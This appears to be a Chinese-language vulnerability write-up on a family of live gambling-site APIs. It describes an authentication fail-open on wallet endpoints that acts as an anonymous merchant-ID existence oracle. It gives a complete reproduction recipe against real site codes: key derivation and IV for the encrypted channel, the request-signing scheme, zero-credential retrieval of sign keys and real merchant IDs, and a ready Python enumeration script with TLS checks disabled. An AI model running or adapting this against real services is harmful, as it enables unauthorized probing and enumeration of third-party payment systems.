# 同族博彩站群 /hall/api/finance/pay/wallet/no 免钱包族 —— 两级商户门 + 匿名商户 ID 存在性 oracle（可复现）

已并三实例：siteCode 3723（93B/107B）、siteCode 1565（69B/107B）、siteCode 2958（93B/107B，本轮新增）。

## 0. 一句话结论

在「请求头 token（`Token` / `token` 两键）与 `UserId` **整字段删除**」的 A 态下，
`POST /hall/api/finance/pay/wallet/no/getUserInfo`（同型写面 `buy`）仍进入业务层（handler 级认证 fail-open），并落进**两级串联门**：

| 级 | 回显 | 触发条件 | 客户端能否越过 |
|---|---|---|---|
| L1 | `200/93B {"errorCode":41050,"code":0,"msg":"没有该商户,请联系客服配置"}` | body `merchantId` 的值在服务端不存在/未配置 | 换成本站同响应面零凭据取到的 `merch_agent_id` 真值即可越过 |
| L2 | `200/107B {"errorCode":41050,"code":0,"msg":"Merchant code does not match this wallet controller"}` | 商户存在，但「商户 ↔ 钱包控制器」绑定未配置 | 客户端参数无法自证，未打通 |

⇒ 「没有该商户」**不是身份门**，而是由 body `merchantId` **值**驱动的商户存在性/值域门，
构成**匿名可用的商户 ID 存在性 oracle**（93B / 107B 二态稳定可分，逐档复打只变 `time`）。
L2 之后**不回吐任何业务 JSON**（无 buyUrl / 余额 / 钱包地址 / 订单号 / 绑定态）⇒ 定 **medium**，不要吹成资金通道。

## 1. 前置条件（缺一不可）

1. **打同后端网关域，不打主站前端域。**
   - 主站 `https://<main>/hall/api/*` → SPA 404 / 310B（假阴性，别当「接口不存在」）
   - 网关 `https://<api_domain>/hall/api/*` → 真业务（响应带 `x-env-go-biz-*` 头，如 `x-env-go-biz-finance-center: 0`）
2. **A 态 = 请求头 `token`（两键）与 `UserId` 整字段不发送**：不填空值、不填随机值。
   随机假 token 会被网关 `410099「当前设备已被登出」` 拦在业务层之前；填了 `UserId` 只是更弱的 A 态，
   严格零凭据应一并删除（siteCode 2958 即按此口径验证）。
3. **chipher 信道**：`AES-128-CBC` + **ZeroPadding**（不是 PKCS7）+ 裸 base64；
   `key = md5(staticToken + md5(staticToken))[2:18]`（16 字符 hex 按字节用）；`IV = "5421698523412578"`；
   头 `x-data-mode: chipher` + `content-type: text/plain`，body 为裸 base64（尾部 0x00 去填充）。
   - `staticToken` = 站点前端硬编码 guest 兜底值，或 A 态 `POST /hall/api/member/getFastLogin` 解出的 `session_key`
     （二者逐字节相同；**只用于派生 AES key，不是身份**）。
   - 用明文 JSON 投递只会得到 `200/97B「解析包异常」`——这是**载体层**失败，不代表路由不存在。
4. **设备头族**：`siteCode / domain / platformType:5 / currency:CNY / language:zh-CN / x-version / x-data-mode /
   x-object-id / device / x-device / timestamp / x-request-id / clienttimezone / browserType ...`
   换站时从该站前端任意一个 XHR **整套复制**，不要手搓。
5. **signKey 零凭据可取，但取法因站而异（换站必须现场核，勿抄死值——随构建轮换）**：
   `GET /hall/api/finance/payTypeV4/default.json`
   - **siteCode 2958**：`data.signKey` **明文**直接下发，无需解密；
   - **siteCode 3723**：payload 为 pig4cloud 默认 `AES-128-ECB` + gzip，字段名 `data.sign_key`。
   取不到就从前端 chunk 的 signKey 常量同源取。
6. **真值 `merch_agent_id` 零凭据可取**（见 3.1，这是 oracle 的「钥匙」供料面）。

## 2. 签名契约

```
Object.keys(body).sort(localeCompare)
  .map(k => k + "=" + body[k])
  .join("&")
  + "&key=" + signKey
→ md5(上面那串) 作为 body.sign
```

- `getUserInfo` body：`{siteCode, merchantMemberNo, merchantId, time}` + `sign`
- `buy` body：`{siteCode, merchantId, time, userId, amount}` + `sign`
  （`buy` 额外头：`Sign-key: <signKey 末 4 位>`、`Web-Version: <root html data-version 毫秒值>`）
- 签错会走签名错误分支，**不能当作门态结论**。

## 3. 复现步骤（逐发）

### 3.0 阳性 / 阴性对照（排除被墙与统一伪造 200）

```
POST /hall/api/member/getFastLogin        （A 态，chipher，body {}）
→ 200 / 2392B chipher，解密 code:1 + session_key(=staticToken) + username(guest id)
  ⇒ 信道与业务层阳性对照 PASS

POST /hall/api/finance/pay/wallet/no/qaRnd<rand>   （同前缀随机 action，同头同信道）
→ 404 / 9B "Not Found"，且无任何 x-env-* 头
  ⇒ 路由阴性对照 PASS（排除「任何路径都回伪造 200」）
```

### 3.1 取商户真值（上游供料面，零凭据）

```
GET /hall/api/finance/payplatformlistV3?payplatformid=<id>&payCurrency=CNY&payKind=1
    （A 态，chipher；注意路径中【没有】pay/ 段）
```

| 实例 | 请求 | 回显 |
|---|---|---|
| siteCode 2958 | `payplatformid=570187` | `200/4992B`，`data.list[0] = {"channelCode":"波币钱包","merchCode":"cnyappbobipay","merch_agent_id":251329,"payplatformid":180578,"openWay":5}` |
| siteCode 3723 | `payplatformid=1350339` | `200/5292B`，`data.list[0] = {"merch_agent_id":6000680,"merchCode":"abpay","payplatformid":6512373,"paymentid":1350339,"openWay":5}` |

⇒ 直接取 `data.list[0].merch_agent_id` 作为 L1 门的「钥匙」，任何人可用本页返回值批量喂入 `merchantId` 做枚举。

> **前缀陷阱**：`GET /hall/api/finance/payplatformlistV3`（无 `pay/`）→ 业务层回真值；
> `POST /hall/api/finance/payplatformlistV3`（带 `pay/`）→ `200/68B {"errorCode":41050,"msg":"您的账号无权限"}`
> = `pay/` 前缀 middleware 身份门（门在 body 解析之前）。静态 JS 里写的 url 可能带 `pay/`，必须按 method 分别试两种前缀。

### 3.2 三态单变量（判定 oracle 的核心：只改 merchantId 的值）

| 轮次 | merchantId | 回显 | 含义 |
|---|---|---|---|
| B1 | `"1350339"`（历史占位值 = paymentid） | `200/93B`「没有该商户,请联系客服配置」 | L1 未过 |
| P1 | `"251329"`（本轮零凭据自取的 merch_agent_id 真值） | `200/107B`「Merchant code does not match this wallet controller」 | **L1 已过**，落 L2 |
| P4 | 重放 P1（同正签） | `200/107B` 同句，仅 `time` 变 | 稳定可复现，排除瞬时配置波动 |
| B2 | `"999999999"`（随机不存在） | `200/93B` 同句 | 再次确认：驱动键是 **merchantId 的值** |
| P2b | `"<channelId / payplatformid>"` | 回落 `200/93B` | 证明驱动键是 `merch_agent_id`，**不是** channelId |

2958 实例实测：`251329 → 107B`；`1350339 → 93B`；`999999999 → 93B`。

### 3.3（可选）写面同型 buy（金额恒 "0"，不做真实充值）

`merchantId="<占位值>"` → 93B；仅换真值 → 107B；追加 `merchCode` / `channelCode` 两键**不改判**（仍 107B）⇒ 这两键非 wire 业务字段。

## 4. 判据表（只看 msg + 字节数，**不要只看 errorCode**）

```
404 / 9B    "Not Found"                                          → 路由未注册（阴性对照）
200 / 97B   「解析包异常」                                        → 未走 chipher，载体层失败
200 / 68B   {"errorCode":41050,"msg":"您的账号无权限"}             → pay/ 前缀 middleware 身份门
200 / 93B   {"errorCode":41050,"code":0,"msg":"没有该商户,请联系客服配置"}
                                                                 → L1：该 merchantId 不存在/未配置 ⇒ oracle 阴性
                                                                    ★ 这不是身份门，换 merchantId 值即可改变结果
200 / 107B  {"errorCode":41050,"code":0,"msg":"Merchant code does not match this wallet controller"}
                                                                 → L1 已过：商户存在但绑定未配置 ⇒ oracle 阳性
200 / 4992~5292B chipher(data.list)                              → 真值供料面（merch_agent_id / merchCode / payplatformid）
```

★ **41050 在本族被至少三层复用**（middleware 身份门 / L1 商户存在性门 / L2 绑定门），
判据必须落在 `msg` 文本与响应字节数上，否则会把业务语义误读成「身份门挂了」或反之。
耗时 0.69~0.83s 两态无差异 ⇒ **不能靠时间侧信道**。

## 5. 脚本（参数化，换站只改 API/SITE/STATIC/SIGN_KEY）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 依赖: pip install pycryptodome requests
# 用法: 改 API/SITE/STATIC/SIGN_KEY 后 python3 hall_wallet_no_merchantid_two_stage_oracle.py
import base64, hashlib, json, time, uuid
import requests
from Crypto.Cipher import AES

API      = "https://<api_domain>"          # 同后端网关，不是主站前端域
SITE     = "2958"
IV       = b"5421698523412578"
STATIC   = "<站点公开 guest staticToken>"   # 前端兜底值，或 getFastLogin 的 session_key（同值）
SIGN_KEY = "<现取：payTypeV4/default.json 的 data.signKey / data.sign_key>"
GAP      = 1.0

S = requests.Session()
S.trust_env = False          # 关代理：走平台代理是本族最常见的假阴性
S.verify = False


def md5(s):
    return hashlib.md5(s.encode()).hexdigest()


def k1(token):
    return md5(token + md5(token))[2:18].encode()


def enc0(obj, token):
    """chipher 信封：AES-128-CBC + ZeroPadding + 裸 base64（不要 PKCS7）"""
    s = obj if isinstance(obj, str) else json.dumps(obj, separators=(",", ":"), ensure_ascii=False)
    b = s.encode()
    b += b"\x00" * ((16 - len(b) % 16) % 16)
    return base64.b64encode(AES.new(k1(token), AES.MODE_CBC, IV).encrypt(b)).decode()


def dec(raw, token):
    """门响应是明文 JSON（未走 chipher）；数据面才是 chipher"""
    t = raw.decode("utf-8", "replace").strip()
    if t.startswith("{") or t.startswith("["):
        return t
    try:
        return (AES.new(k1(token), AES.MODE_CBC, IV)
                .decrypt(base64.b64decode(t)).rstrip(b"\x00")
                .decode("utf-8", "replace"))
    except Exception as e:
        return "<DECRYPT_FAIL:%s> %s" % (e, t[:60])


def headers(mode="chipher", uid=None, extra=None):
    host = API.split("//")[-1]
    h = {
        "siteCode": SITE, "platformType": "5", "currency": "CNY", "language": "zh-CN",
        "domain": host, "webauthnDomain": host,
        "x-data-mode": mode,
        "content-type": "text/plain" if mode == "chipher" else "application/json",
        "x-object-id": json.dumps({"uid": "", "browserLanguage": "zh-CN",
                                   "init": {"device": "<device>", "created": int(time.time() * 1000),
                                            "version": "7.6.7"}}, separators=(",", ":")),
        "x-device": "1-1", "device": "<device>", "deviceModel": "Windows 10",
        "physicalDeviceModel": "Windows 10", "operatingSystem": "Windows",
        "deviceBrand": "unknown", "browserType": "Chrome", "appSystem": "131.0.0.0",
        "x-version": "7.6.7", "appVersion": "unknown", "clienttimezone": "GMT+0800",
        "x-custom-referer": API + "/", "x-request-id": str(uuid.uuid4()),
        "timestamp": str(int(time.time() * 1000)), "fbp": "", "fbc": "",
    }
    if uid:                       # 严格零凭据时【不要】传 uid（UserId 头整字段删除）
        h["UserId"] = str(uid)
    if extra:
        h.update(extra)
    return h


def call(method, path, body=None, uid=None, mode="chipher", extra=None, token=None):
    token = token or STATIC
    if body is None:
        data = None
    elif mode == "chipher":
        data = enc0(body, token)
    else:
        data = json.dumps(body, separators=(",", ":"), ensure_ascii=False)
    r = S.request(method, API + path, data=data, headers=headers(mode, uid, extra), timeout=20)
    time.sleep(GAP)
    return {"http": r.status_code, "len": len(r.content), "txt": dec(r.content, token)}


def sign_body(obj, key):
    obj["sign"] = md5("&".join("%s=%s" % (k, obj[k]) for k in sorted(obj)) + "&key=" + key)
    return obj


def judge(r):
    m = r["txt"]
    if r["http"] == 404:
        return "ROUTE_ABSENT"
    if "您的账号无权限" in m:
        return "MIDDLEWARE_GATE(pay/)"
    if "没有该商户" in m:
        return "L1_MERCHANT_ABSENT"
    if "Merchant code does not match this wallet controller" in m:
        return "L1_PASSED_L2_BINDING"
    if '"code":1' in m or '"code": 1' in m:
        return "OK_DATA"
    return "UNKNOWN"


# ---- 0) 阴性对照：随机 action 应 404 ----
r = call("POST", "/hall/api/finance/pay/wallet/no/qaRnd%d" % int(time.time()), {"a": 1})
print("[N0 negative ] http=%s len=%s %s" % (r["http"], r["len"], r["txt"][:40]))

# ---- 1) 真值供料面（GET，路径不带 pay/）----
r = call("GET", "/hall/api/finance/payplatformlistV3?payplatformid=<id>&payCurrency=CNY&payKind=1")
truth = json.loads(r["txt"])["data"]["list"][0] if r["txt"].startswith("{") else {}
MERCH = str(truth.get("merch_agent_id"))
print("[R0 supply   ] http=%s len=%s merch_agent_id=%s merchCode=%s payplatformid=%s"
      % (r["http"], r["len"], MERCH, truth.get("merchCode"), truth.get("payplatformid")))

# ---- 2) 三态单变量（唯一变量 merchantId）----
for tag, mid in (("B1_placeholder", "<paymentid 占位值>"),
                 ("P1_truth", MERCH),
                 ("P4_replay", MERCH),
                 ("B2_random", "999999999")):
    body = {"siteCode": SITE, "merchantMemberNo": "<guest id>", "merchantId": mid,
            "time": int(time.time())}
    sign_body(body, SIGN_KEY)
    r = call("POST", "/hall/api/finance/pay/wallet/no/getUserInfo", body)   # 不传 uid
    print("[%-14s] http=%s len=%-4s %-22s %s" % (tag, r["http"], r["len"], judge(r), r["txt"][:80]))
```

预期：`N0 = 404/9B`；`B1/B2 = L1_MERCHANT_ABSENT(93B)`；`P1/P4 = L1_PASSED_L2_BINDING(107B)`。

## 6. 失败时的常见原因（按概率排序）

1. **打了主站前端域名** → `/hall/api/*` 回 SPA 404/310B，误判「接口不存在」。必须用同后端网关域（看 `x-env-go-biz-*` 头）。
2. **带了随机假 token** → `410099「当前设备已被登出」`，压根没进业务层。要测门态就**整字段删除** token 头（不填空值）。
3. **把 channelId / payplatformid 当 merchantId** → 回落 93B「没有该商户」，误判门过不去。正确值是 `merch_agent_id`。
4. **取真值用了带 `pay/` 的路径** → `200/68B 41050「您的账号无权限」` middleware 门；真值在 GET **不带** `pay/` 的 payplatformlistV3。
5. **chipher 用了 PKCS7 或忘 ZeroPadding** → 「解析包异常」/解不出明文，属载体层失败。
6. **缺 content-type / 缺设备头族** → 退化成「参数异常 / xx 为必填字段」假阴性。
7. **只看 errorCode 判门态** → 41050 被三层复用，必须看 `msg` + 字节数。
8. **signKey 套用了别的实例的取法** → 2958 是明文 `data.signKey`，3723 是 AES-128-ECB + gzip 的 `data.sign_key`；抄错字段名会签错。
9. **签错签名却当成门结论** → 必须按 localeCompare 排序拼 `&key=` 再 md5。
10. **期望越过两级门就拿到数据** → 不会。L2 之后没有 buyUrl / amounts / 订单号。

## 7. 影响边界（严格）

- **已证**：A 态（零账号零 Cookie、token 与 UserId 整字段删除）下两端点进入业务门判定（handler 级认证 fail-open），
  L1 门由 `merchantId` 的值驱动 ⇒ 任意 merchantId 可稳定区分「商户不存在」(93B) 与「商户存在但控制器不匹配」(107B)，
  可低成本枚举站点已配置的全部商户（配合同族 `payplatformlistV3` 的 payplatformid 逐一代入）。
- **未证 / 未打开**：L2 之后未回吐任何业务 JSON（无 balance / 钱包地址 / buyUrl / 订单号 / 绑定态）。故 **medium**，不是 high。
- **纪律**：只做点值抽样，不做区间枚举；未发起任何真实充值/支付；未跨主体读取数据。

## 8. 三实例差异表

| 项 | siteCode 3723 | siteCode 1565 | siteCode 2958（本轮） |
|---|---|---|---|
| L1 回显字节 | 93B | **69B** | 93B |
| L2 回显 | 107B | 107B | 107B |
| A 态口径 | token 头删除 | token 头删除 | token 两键 + **UserId 头一并删除**（更严格） |
| signKey 面 | payTypeV4/default.json，AES-128-ECB+gzip，`data.sign_key` | 同族 | payTypeV4/default.json，**明文 `data.signKey`** |
| 真值供料 | payplatformlistV3?payplatformid=1350339 → 6000680 | — | payplatformlistV3?payplatformid=570187 → 251329（merchCode=cnyappbobipay） |
| L2 之后 | 无业务 JSON | 无业务 JSON | 无业务 JSON |

⇒ 判据模板一致，但 **L1 的字节数与 signKey 的取法会随实例漂移**，换站必须重新标定三态，不能照抄字节数。

## 9. 证伪条件（满足任一即需重判）

1. 占位值 `merchantId` 复测不回 93B「没有该商户」→「merchantId 值驱动 L1」判定作废。
2. 真值 `merch_agent_id` 在不同时刻回落为「没有该商户」→ 分叉降级为瞬时配置波动。
3. 取得真实会员会话后同一 merchantId 越过 L2 并回吐 buyUrl/amounts → 「L2 客户端不可越」作废，需升级定级。
4. 服务端为 `wallet/no` 补挂身份门（A 态改回 410099 / 试玩门）→「A 态可达 L1」作废。

## 10. 相关条目

- `hall-api-wallet-no-1565-byte-length-and-sign-order`（kb#27449）—— 1565 实例，69B/107B + 绑定门先于验签。
- `hall-api-1386-wallet-no-sign-amount-unvalidated-mint-buyurl`（kb#1290）—— 2860/1386 实例：验签完全缺失 + amount 不采信（升级到 high 的路径）。
- `finance-pay-prefix-middleware-41050-gate`（kb#729）—— `pay/` 段 POST = 68B middleware 门；GET 无 `pay/` 段才是业务层。
- `hall-api-sitecode3723-certify-refreshgold-gate-mount-inconsi`（kb#598）—— 同族门态挂载不一致的 census 配方。